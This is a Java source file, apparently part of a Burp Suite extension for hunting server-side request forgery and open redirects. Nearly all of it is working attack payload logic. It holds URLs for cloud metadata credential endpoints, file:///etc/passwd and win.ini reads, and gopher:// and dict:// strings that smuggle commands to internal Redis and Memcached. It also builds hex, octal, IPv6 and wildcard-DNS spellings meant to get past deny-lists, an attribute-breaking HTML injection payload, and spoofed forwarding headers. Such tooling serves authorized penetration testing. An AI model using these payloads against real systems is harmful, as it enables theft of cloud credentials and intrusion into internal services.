package io.github.begdebekir.burp.ssrfhunter;

import java.net.URLDecoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.regex.Pattern;

/** Pure logic: which parameters look like URLs and what to inject into them. */
public final class SsrfLogic {
    private SsrfLogic() {}

    static final Pattern NAME = Pattern.compile("(?i)^(.*[_-])?(url|uri|link|href|src|dest|destination|redirect|redirect_?ur[il]|return|return_?ur[il]|"
            + "returnto|return_to|next|continue|callback|callback_?url|webhook|hook|endpoint|target|proxy|fetch|load|image|img|"
            + "image_?url|avatar|icon|logo|feed|rss|host|domain|site|website|server|path|file|document|pdf|out|"
            + "goto|go|to|forward|navigation|reference|ref|u|imageurl|picture|preview|import|download|upload_?url|wsdl|xml_?url|"
            + "template_?url|uri_?template)([_-].*)?$");
    static final Pattern URLISH_VALUE = Pattern.compile("(?i)^(https?|ftp|gopher|file|dict|ldap|s3|ws|wss)(:|%3a)(//|%2f%2f)|^//|^(%2f){2}|^www\\.");
    static final Pattern HOSTISH_VALUE = Pattern.compile("(?i)^[a-z0-9]([a-z0-9-]{0,61}[a-z0-9])?(\\.[a-z0-9]([a-z0-9-]{0,61}[a-z0-9])?)+(:\\d+)?(/.*)?$");

    public enum Shape { URL, HOST, OTHER }

    public static Shape shape(String rawValue) {
        String v = decode(rawValue).trim();
        if (URLISH_VALUE.matcher(v).find()) return Shape.URL;
        if (HOSTISH_VALUE.matcher(v).matches() && v.contains(".") && !v.matches("[\\d.]+") && !v.matches("(?i).*\\.(png|jpe?g|gif|webp|css|js|mjs|svg|ico|html?|php|aspx?|jsp|pdf|txt|csv|json|xml|zip|gz|docx?|xlsx?|pptx?|mp[34]|exe|log|bak|map)$"))
            return Shape.HOST;
        return Shape.OTHER;
    }

    /** Is this parameter worth testing for SSRF / open redirect? */
    public static boolean candidate(String name, String rawValue) {
        return shape(rawValue) != Shape.OTHER || NAME.matcher(name == null ? "" : name).matches();
    }

    public record Variant(String label, String value) {}

    /** Payload values for one Collaborator/OAST host. */
    public static List<Variant> variants(String rawValue, String host) {
        List<Variant> out = new ArrayList<>();
        Shape s = shape(rawValue);
        out.add(new Variant("http URL", "http://" + host + "/"));
        if (s == Shape.HOST) out.add(new Variant("bare host", host));
        else out.add(new Variant("https URL", "https://" + host + "/"));
        return out;
    }

    /**
     * HTML that a server-side renderer (PDF generator, headless browser, link preview, HTML e-mail, Markdown) loads: image,
     * stylesheet, iframe and Markdown image references to the OAST host. The quote and bracket first close a surrounding attribute.
     */
    public static String rendererPayload(String host) {
        return "\"'><img src=\"http://" + host + "/img\"><link rel=\"stylesheet\" href=\"http://" + host + "/css\">"
                + "<iframe src=\"http://" + host + "/frame\"></iframe>![x](http://" + host + "/md)";
    }

    /** Free-text parameters (names, titles, comments, bodies) that may end up in a rendered document. */
    public static boolean textual(String name, String rawValue) {
        String v = decode(rawValue == null ? "" : rawValue).trim();
        if (candidate(name, rawValue)) return false;
        return !v.matches("(?i)-?\\d+(\\.\\d+)?|true|false|null|[0-9a-f-]{32,36}");
    }

    /** Value used when only one request per insertion point is wanted. */
    public static String primary(String rawValue, String host) {
        return shape(rawValue) == Shape.HOST ? host : "http://" + host + "/";
    }

    public static final String[] HEADERS = {"Referer", "X-Forwarded-For", "X-Forwarded-Host", "True-Client-IP", "X-Real-IP",
            "X-Client-IP", "Forwarded", "Contact", "From", "X-Wap-Profile", "X-Original-URL", "X-Host", "CF-Connecting-IP"};

    public static String headerValue(String header, String host) {
        return switch (header) {
            case "Referer", "X-Wap-Profile", "X-Original-URL" -> "http://" + host + "/";
            case "Forwarded" -> "for=" + host + ";host=" + host;
            case "From", "Contact" -> "root@" + host;
            default -> host;
        };
    }

    /** Location header points at the injected value → open redirect. */
    public static boolean redirectsTo(String location, String host) {
        if (location == null) return false;
        String l = location.trim().toLowerCase();
        String h = host.toLowerCase();
        return l.startsWith("http://" + h) || l.startsWith("https://" + h) || l.startsWith("//" + h) || l.equals(h) || l.startsWith(h + "/");
    }

    /** An internal target whose content has an unmistakable signature when the server fetches it and returns the body. */
    public record Internal(String label, String url, Pattern signature) {}

    public static final List<Internal> INTERNAL = List.of(
            new Internal("AWS metadata (IMDSv1)", "http://169.254.169.254/latest/meta-data/", Pattern.compile("(?m)^(ami-id|instance-id|iam/|hostname|local-ipv4)\\b")),
            new Internal("AWS metadata (decimal IP)", "http://2852039166/latest/meta-data/", Pattern.compile("(?m)^(ami-id|instance-id|iam/|hostname|local-ipv4)\\b")),
            new Internal("Alibaba / OpenStack metadata", "http://100.100.100.200/latest/meta-data/", Pattern.compile("(?m)^(instance-id|image-id|hostname|zone-id)\\b")),
            new Internal("DigitalOcean metadata", "http://169.254.169.254/metadata/v1.json", Pattern.compile("\"droplet_id\"\\s*:")),
            new Internal("local file /etc/passwd", "file:///etc/passwd", Pattern.compile("root:[x*!]?:0:0:")),
            new Internal("local file win.ini", "file:///c:/windows/win.ini", Pattern.compile("(?i)\\[(fonts|extensions|mci extensions)\\]")),
            new Internal("localhost SSH banner", "http://127.0.0.1:22/", Pattern.compile("SSH-\\d\\.\\d+-")),
            new Internal("localhost Redis", "http://127.0.0.1:6379/", Pattern.compile("-ERR (wrong number|unknown command)|-DENIED Redis")),
            new Internal("localhost Elasticsearch", "http://127.0.0.1:9200/", Pattern.compile("\"cluster_name\"\\s*:.*\"tagline\"\\s*:", Pattern.DOTALL)),
            new Internal("Docker API", "http://127.0.0.1:2375/version", Pattern.compile("\"ApiVersion\"\\s*:.*\"KernelVersion\"", Pattern.DOTALL)),
            // Protocol smuggling: URL schemes that let the attacker speak raw TCP to internal services.
            new Internal("Redis via gopher://", "gopher://127.0.0.1:6379/_INFO%0d%0aQUIT%0d%0a", Pattern.compile("redis_version:\\d")),
            new Internal("Redis via dict://", "dict://127.0.0.1:6379/INFO", Pattern.compile("redis_version:\\d")),
            new Internal("Memcached via gopher://", "gopher://127.0.0.1:11211/_stats%0d%0aquit%0d%0a", Pattern.compile("STAT (pid|uptime|curr_connections) \\d")));

    /**
     * Alternative spellings of an internal host that naive deny-lists ("169.254.169.254", "127.0.0.1", "localhost") miss but
     * URL parsers and resolvers still map to the same address. [label, url] pairs; empty for hosts without known variants.
     */
    public static List<String[]> bypassVariants(String url) {
        List<String[]> out = new java.util.ArrayList<>();
        java.util.regex.Matcher m = Pattern.compile("^([a-z]+://)(169\\.254\\.169\\.254|127\\.0\\.0\\.1)(:\\d+)?(/.*)?$").matcher(url);
        if (!m.matches()) return out;
        String scheme = m.group(1), port = m.group(3) == null ? "" : m.group(3), path = m.group(4) == null ? "/" : m.group(4);
        String[][] hosts = m.group(2).startsWith("169")
                ? new String[][]{{"IPv4-mapped IPv6", "[::ffff:a9fe:a9fe]"}, {"hex IP", "0xa9fea9fe"}, {"octal IP", "0251.0376.0251.0376"},
                {"wildcard DNS (nip.io)", "169.254.169.254.nip.io"}, {"AWS internal name", "instance-data"}}
                : new String[][]{{"short IPv4 (127.1)", "127.1"}, {"IPv6 loopback", "[::1]"}, {"0.0.0.0", "0"}, {"wildcard DNS (localtest.me)", "localtest.me"}};
        for (String[] h : hosts) out.add(new String[]{h[0], scheme + h[1] + port + path});
        return out;
    }

    /** Does the response prove the internal fetch (signature present now, absent in the baseline)? */
    public static String internalHit(Internal t, String baselineBody, String body) {
        if (body == null) return null;
        java.util.regex.Matcher m = t.signature().matcher(body);
        if (!m.find()) return null;
        if (baselineBody != null && t.signature().matcher(baselineBody).find()) return null;
        return m.group();
    }

    static String decode(String v) {
        try {
            return URLDecoder.decode(v == null ? "" : v, StandardCharsets.UTF_8);
        } catch (IllegalArgumentException e) {
            return v == null ? "" : v;
        }
    }
}
